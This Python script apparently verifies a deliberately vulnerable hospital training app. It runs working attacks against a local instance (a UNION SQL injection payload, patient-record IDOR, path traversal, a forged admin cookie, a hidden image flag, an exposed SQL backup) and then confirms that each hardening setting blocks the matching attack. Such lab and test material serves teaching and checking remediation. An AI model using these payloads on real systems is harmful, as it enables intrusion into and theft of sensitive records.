#!/usr/bin/env python3
"""Proves the hospital training target is really exploitable, then really patchable.

Acts as the attacker over plain HTTP (no backend helpers), recovers all six
flags, and then flips each key in hardening.json and confirms the matching
exploit stops working. Run against a locally started hospital app:

    python3 hospital/verify.py http://127.0.0.1:8070 /path/to/hospital-dir
"""
from __future__ import annotations

import json
import re
import sys
from pathlib import Path

import httpx

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8070").rstrip("/")
HDIR = Path(sys.argv[2]) if len(sys.argv) > 2 else None
FLAG = re.compile(r"CLX\{[0-9a-f]{16}\}")
n = 0


def ok(cond, msg):
    global n
    if not cond:
        print("FAIL ", msg)
        sys.exit(1)
    n += 1
    print("ok   ", msg)


def harden(**keys):
    cfg = json.loads((HDIR / "hardening.json").read_text()) if (HDIR / "hardening.json").exists() else {}
    cfg.update(keys)
    (HDIR / "hardening.json").write_text(json.dumps(cfg))


c = httpx.Client(base_url=BASE, timeout=30)

# 1) SQL injection via UNION in /api/search
inj = "zzz' UNION SELECT 1,(SELECT value FROM config WHERE name='vault_secret'),3-- -"
body = c.get("/api/search", params={"q": inj}).text
m = FLAG.search(body)
ok(m, f"SQLi (UNION) leaks the config secret: {m.group(0) if m else '—'}")
sqli_flag = m.group(0)

# 2) IDOR: read another patient's record directly
j = c.get("/api/patients/1003").json()
m = FLAG.search(json.dumps(j, ensure_ascii=False))
ok(m, f"IDOR exposes patient 1003's note: {m.group(0) if m else '—'}")

# 3) Path traversal in the download endpoint
for depth in range(1, 7):
    t = c.get("/download", params={"file": "../" * depth + "private/flag.txt"}).text
    if FLAG.search(t):
        break
ok(FLAG.search(t), f"path traversal reads private/flag.txt ({depth} levels up)")

# 4) Broken auth: set role=admin cookie, read the dashboard
t = c.get("/admin", cookies={"role": "admin"}).text
ok(FLAG.search(t), "role=admin cookie unlocks the admin dashboard flag")

# 5) Steganography: flag hidden in the scan PNG (recoverable with `strings`)
png = c.get("/static/scans/chest-xray.png").content
ok(png[:8] == b"\x89PNG\r\n\x1a\n" and FLAG.search(png.decode("latin-1")), "flag hidden inside chest-xray.png")

# 6) Exposed backup
t = c.get("/backup.sql").text
ok("INSERT INTO staff" in t and FLAG.search(t), "forgotten backup.sql leaks credentials + flag")

print(f"\n-- all 6 flags recovered --")

# ---- now prove remediation really works (needs the hospital dir) --------------------------
if HDIR and (HDIR / "hardening.json").exists():
    harden(sqli_parameterized=True)
    ok(not FLAG.search(c.get("/api/search", params={"q": inj}).text), "after fix: SQLi no longer leaks the secret")
    harden(patients_require_owner=True)
    ok(c.get("/api/patients/1003").status_code == 403, "after fix: IDOR blocked (403 without ownership)")
    harden(download_sandboxed=True)
    ok(not FLAG.search(c.get("/download", params={"file": "../" * 4 + "private/flag.txt"}).text),
       "after fix: path traversal blocked")
    harden(admin_real_auth=True)
    ok(c.get("/admin", cookies={"role": "admin"}).status_code == 403, "after fix: forged admin cookie rejected")
    harden(backup_removed=True)
    ok(c.get("/backup.sql").status_code == 404, "after fix: backup.sql removed")
    harden(sqli_parameterized=False, patients_require_owner=False, download_sandboxed=False,
           admin_real_auth=False, backup_removed=False)  # reset for the next run
    print("-- all 5 config remediations verified --")
else:
    print("skip  remediation checks (pass the hospital dir as arg 2)")

print(f"\nALL {n} HOSPITAL CHECKS PASSED")
